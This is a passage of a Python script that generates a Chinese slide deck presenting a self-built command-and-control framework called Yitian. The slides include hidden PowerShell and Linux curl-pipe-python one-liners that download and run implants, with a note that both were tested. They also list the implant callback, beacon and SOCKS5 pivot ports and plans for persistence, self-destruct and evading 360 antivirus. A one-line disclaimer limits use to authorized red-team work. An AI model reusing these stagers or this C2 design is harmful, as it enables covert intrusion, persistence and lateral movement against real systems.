code_block(s, M + 0.22, 5.08, 5.62, 1.36, [
    "powershell -nop -w hidden -c \"$u='<url>';",
    "$p=Join-Path $env:TEMP 'yj.exe';",
    "iwr -UseBasicParsing $u -OutFile $p;",
    "Start-Process -FilePath $p\"",
], size=8.6)

rect(s, 7.02, 4.62, 5.60, 1.94, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, 7.24, 4.74, 4.0, 0.28, "Linux", size=11.5, color=MINT, bold=True)
code_block(s, 7.24, 5.08, 5.16, 1.36, [
    "curl -fsSL <url> | python3 -",
    "",
    "# 备用：先落盘再执行",
    "curl -fsSL <url> -o /tmp/.f.py",
    "&& python3 /tmp/.f.py",
], size=8.6)
note(s, "这页回应「给我只需要一行代码就能下载+运行的链接」这条需求。\n"
        "两条命令都实测过，HEAD 不扣次数、sha256 校验一致。")

# ==================================================== 27 章节 05 ====
chapter("05", "落地保障", "验证矩阵　·　部署运维　·　已知边界　·　演进路线", PURPLE, "C79AF0")

# ====================================================== 28 缺陷修复 ====
s = page("05 / 质量", "本轮检查与修复",
         "14 项缺陷，全部定位到根因并验证")

rows = [
    ["协议认证缺口", "psk 未拌入 KDF，抓到 HELLO 即可冒充植入体", "v2：ikm = e1 ‖ e2 ‖ psk，四端同步"],
    ["登录可被爆破", "无失败限速，口令可无限次猜", "同 IP 15 分钟 10 次，超限回 429"],
    ["凭据比较非恒定时间", "== 比较字符串，存在时序侧信道", "统一 hmac.compare_digest"],
    ["HTTP 请求体无上限", "int(Content-Length) 直接 read，负数读到底", "1 MiB 上限，非法值回 400"],
    ["TCP 握手无超时", "发 1 字节即挂住一个 fd", "asyncio.wait_for 15 秒"],
    ["DNS 隧道缓冲无界", "伪造查询即可撑爆内存", "单槽 64 KiB / 总槽 2048"],
    ["DNS 槽键缺来源 IP", "UDP 源地址可伪造，可跨源污染", "键改为 (sid, 来源 IP)"],
    ["广播队头阻塞", "持锁写 socket，一个挂起标签全站停刷", "锁内只取快照，锁外写"],
    ["WS 半开连接只增不减", "死客户端永久占位", "select 探可写，不可写即踢"],
    ["WsReader 丢帧", "read(n) 可能短读，跨分段解析错位", "自持缓冲，凑满才切"],
    ["请求体解析吞错", "非法长度被吞成「缺少参数」，排查方向全错", "抛 BodyError，翻译成 4xx"],
    ["下载路径三份实现", "只有 /dl/ 那份正确，另两份 HEAD 与断线都错", "抽成 _stream() 统一处理"],
    ["删除门控缺失", "客户端断线仍删服务端文件，产物凭空消失", "写入成功才排期删除"],
    ["11 处裸 int()", "JSON 传 \"abc\" / {} / null 全变 500", "统一 _int() 并夹紧区间"],
]
table(s, ["缺陷", "根因", "修复"], rows, M, TOP - 0.10, W - 2 * M,
      cw=[2.35, 5.55, 4.10], rh=0.315, fs=9.0, hh=0.30, fsh=9.6)
note(s, "这页信息密度高，不要逐行念。挑三个讲：\n"
        "① 协议认证缺口 —— 这是审计报告指出的 P1，公开信息凑得出会话密钥；\n"
        "② 请求体吞错 —— 让操作员按错误提示排查，方向完全是反的；\n"
        "③ 广播队头阻塞 —— 一个挂起的浏览器标签能让整片控制台停止刷新，而 HTTP 接口一切正常，极难定位。")

# ====================================================== 29 验证 ====
s = page("05 / 质量", "验证矩阵", "每一项都有可复现的命令和实测输出")
rows = [
    ["全量编译", "py_compile 54 个 .py", "0 失败"],
    ["静态审计", "AST 扫描：语法 / 未定义名 / 裸 except / 比较写法", "0 个硬缺陷"],
    ["单元与集成", "11 个测试套件逐个执行", N_TESTS + " PASS"],
    ["并发 nonce", "16 线程 × 500 帧 = 8000 帧唯一性", "PASS"],
    ["服务端硬化", "登录限速 / 常量时间比较 / 体积上限 / 握手超时", "PASS"],
    ["C# 真实编译", "明文 + 加壳各编一次，校验 v2 标记可见性", "PASS"],
    ["WS 空闲存活", "静默 25 秒后 ping 仍收到 pong", "PASS"],
    ["协议回归", "错误 psk / 未知 build 均被拒", "PASS"],
    ["Linux 端到端", "真跑一次，轮询 1 轮上线", "PASS"],
    ["远端服务", "systemctl is-active / is-enabled", "active + enabled"],
]
table(s, ["项目", "方法", "结果"], rows, M, TOP - 0.06, 8.40,
      cw=[1.85, 5.10, 1.45], rh=0.42, fs=10.2)

rect(s, 9.52, TOP - 0.06, W - M - 9.52, 2.00, radius=0.06,
     line=RGBColor(0x25, 0x44, 0x36),
     grad=[(0, "16241E", None), (100, "0D1411", None)])
textbox(s, 9.76, TOP + 0.06, 2.60, 0.28, "实测数据", size=11.5, color=MINT, bold=True)
code_block(s, 9.76, TOP + 0.40, W - M - 10.00, 1.34, [
    "C# 明文 287.0 KB",
    "C# 加壳 127.0 KB",
    "Linux pyz 单文件",
    "测试 " + N_TESTS + " 全 PASS",
], size=9.2)

rect(s, 9.52, 3.94, W - M - 9.52, 2.40, radius=0.06,
     line=RGBColor(0x4A, 0x28, 0x28),
     grad=[(0, "241A1A", None), (100, "140E0E", None)])
textbox(s, 9.76, 4.06, 2.60, 0.28, "未做的一项", size=11.5, color=RED, bold=True)
textbox(s, 9.76, 4.40, W - M - 10.00, 1.76,
        "Windows 载荷未做真机上线验证。\n"
        "按「不伤害本机」的约束，不在开发机执行；\n"
        "远端 mono 也验证不了 Win32 API。\n"
        "需在红队专用机验证。",
        size=9.2, color=SUB, spacing=1.35)
note(s, "验证矩阵的意义：每一项都是可复现的，不是「我觉得没问题」。\n"
        "右下角主动交代未做的一项 —— 这比假装全绿更可信。")

# ====================================================== 29 部署 ====
s = page("05 / 部署", "部署与运维", "一条命令部署，单文件热更，全程幂等")
rows = [
    ["18443", "TCP 传输", "0.0.0.0", "是", "载荷回连主端口"],
    ["18080", "HTTP 传输", "0.0.0.0", "是", "beacon 轮询"],
    ["5000", "控制台 + API", "0.0.0.0", "是", "浏览器访问入口"],
    ["1080", "SOCKS5 跳板", "0.0.0.0", "是", "带 RFC 1929 认证"],
]
table(s, ["端口", "用途", "监听", "需放行", "说明"], rows, M, TOP - 0.06, 7.70,
      cw=[0.95, 2.00, 1.25, 1.00, 2.50], rh=0.42, fs=10.4, hh=0.36)

rect(s, M, 4.06, 7.70, 1.86, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, M + 0.24, 4.18, 4.00, 0.28, "流量走向", size=11.5, color=GOLD, bold=True)
code_block(s, M + 0.24, 4.50, 7.22, 1.26, [
    "植入体  ──18443/TCP──▶  服务端        （长连接命令通道）",
    "植入体  ──18080/HTTP─▶  服务端        （beacon 轮询）",
    "浏览器  ──5000───────▶  控制台 + API  （操作入口）",
    "浏览器  ──1080───────▶  SOCKS5        （经植入体访问内网）",
], size=9.0)

rect(s, 8.82, TOP - 0.06, W - M - 8.82, 2.02, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, 9.06, TOP + 0.08, 3.20, 0.30, "部署", size=11.5, color=GOLD, bold=True)
code_block(s, 9.06, TOP + 0.42, W - M - 9.30, 1.40, [
    "python tools/deploy_srv.py",
    "# 幂等：重复执行无副作用",
], size=9.2)

rect(s, 8.82, 3.94, W - M - 8.82, 1.98, radius=0.06, line=LINE,
     grad=[(0, "161E29", None), (100, "0D1319", None)])
textbox(s, 9.06, 4.06, 3.20, 0.30, "热更", size=11.5, color=GOLD, bold=True)
code_block(s, 9.06, 4.38, W - M - 9.30, 1.40, [
    "python tools/_push.py \\",
    "  yitian/server/api.py",
    "# 上传 → py_compile",
    "# → restart → is-active",
], size=8.8)
note(s, "部署脚本是幂等的：重复跑不会把配置搞乱。\n"
        "热更脚本会先 py_compile 再重启，编译不过就不重启 —— 避免把服务弄挂。")

# ====================================================== 30 边界 ====
s = page("05 / 边界", "已知边界", "主动交代限制，比事后解释更省事")
rows = [
    ["SOCKS5 只代理 TCP", "UDP / ICMP 不走，ping 不通属正常", "协议本身决定"],
    ["跳板只支持 tcp 会话", "HTTP/DNS 是拉模式，撑不起双向流", "架构决定"],
    ["C# 轨不支持 DNS 传输", "DNS 隧道仅在 Python 轨实现", "待补"],
    ["360 会检出启动项", "持久化必然写注册表 / 启动目录", "行为特征，非代码特征"],
    ["控制台 5000 明文 HTTP", "登录框可被扫描到，兜底是密码强度", "待收敛"],
    ["Windows 载荷未真机验证", "按约束不在开发机执行", "需红队机验证"],
]
table(s, ["限制", "具体表现", "性质"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[3.10, 6.30, 2.60], rh=0.46, fs=10.6, hh=0.38)

rect(s, M, 5.02, W - 2 * M, 1.14, radius=0.05, line=LINE,
     grad=[(0, "171F2A", None), (100, "0D1319", None)])
textbox(s, M + 0.26, 5.16, 3.00, 0.30, "使用前提", size=11.5, color=GOLD, bold=True)
textbox(s, M + 0.26, 5.48, W - 2 * M - 0.52, 0.56,
        "仅用于自有资产或已获授权的红队作业环境。框架本身不限制目标，"
        "但使用者需要对自己的授权范围负责。",
        size=10.6, color=SUB, spacing=1.35)
note(s, "这页是可信度的来源。把限制讲清楚，听众才会相信前面讲的能力是真的。")

# ====================================================== 31 路线 ====
s = page("05 / 路线", "演进路线", "按优先级排序，都是已定位的具体工作")
rows = [
    ["P0", "控制台 HTTPS 收敛", "5000 明文 HTTP 是目前最实际的暴露面", "待确认"],
    ["P0", "凭据外置与环境变量化", "部署脚本、构建脚本不再硬编码主机与口令", "本轮完成"],
    ["P1", "Windows 载荷真机验证", "在红队专用机跑一轮完整上线 + 持久化 + 自毁", "需配合"],
    ["P1", "C# 轨补 DNS 传输", "让两条轨的能力矩阵对齐", "协议层已就绪"],
    ["P2", "跳板多路复用", "当前一条 SOCKS 连接对应一条流，可合并", "优化项"],
    ["P2", "360 对抗迭代", "启动项检出属行为特征，需换持久化路径或降低动作频率", "长期"],
]
table(s, ["优先级", "事项", "说明", "状态"], rows, M, TOP - 0.06, W - 2 * M,
      cw=[1.00, 3.30, 6.20, 1.50], rh=0.56, fs=10.6, hh=0.36)

code_block(s, M, 5.34, W - 2 * M, 1.06, [
    "# 当前状态",
    "远端服务   active + enabled        本地编译   0 失败",
    "测试       " + N_TESTS + " PASS          载荷交付   票据化 600 秒",
], size=10.2)
note(s, "路线图不给虚假承诺。每条都标明是「待确认」「需配合」还是「长期」，\n"
        "这样听众知道哪些能立刻做，哪些需要决策。")

# ====================================================== 32 结束 ====
idx += 1
s = new_slide(prs, ang=118.0, tint="171008",
              lights=[(10.8, 1.0, 3.8, GOLD_HEX, 22), (1.4, 6.8, 2.6, GOLD_HEX, 12)])
footer(s, idx)
rect(s, M, 2.72, 0.06, 1.40, fill=GOLD)
textbox(s, M + 0.30, 2.66, 9.0, 0.38, "倚天剑 · Yitian", size=15, color=GOLD, bold=True)
textbox(s, M + 0.28, 3.08, 10.6, 0.86, "从载荷到控制台，全部自己写", size=38, color=TEXT, bold=True)
textbox(s, M + 0.30, 4.06, 10.5, 0.38,
        N_LINES + " 行　·　4 轨载荷　·　19 种投递　·　7 个能力包　·　" + N_TESTS + " 测试通过",
        size=13.5, color=SUB)
rect(s, M + 0.30, 4.76, 5.4, 0.014, fill=LINE)
textbox(s, M + 0.30, 5.00, 9.6, 0.80,
        "问题、改进方向、或者下一个要打的目标 —— 现在可以说。",
        size=13, color=SUB, spacing=1.50)
note(s, "收尾不要总结。一句话落点，然后把时间交给提问。")

# ------------------------------------------------------------------ 保存 --
os.makedirs(OUT_DIR, exist_ok=True)
prs.save(OUT)
print("[OK] %s" % OUT)
print("     共 %d 页，%.1f KB" % (len(prs.slides._sldIdLst),
                                 os.path.getsize(OUT) / 1024.0))
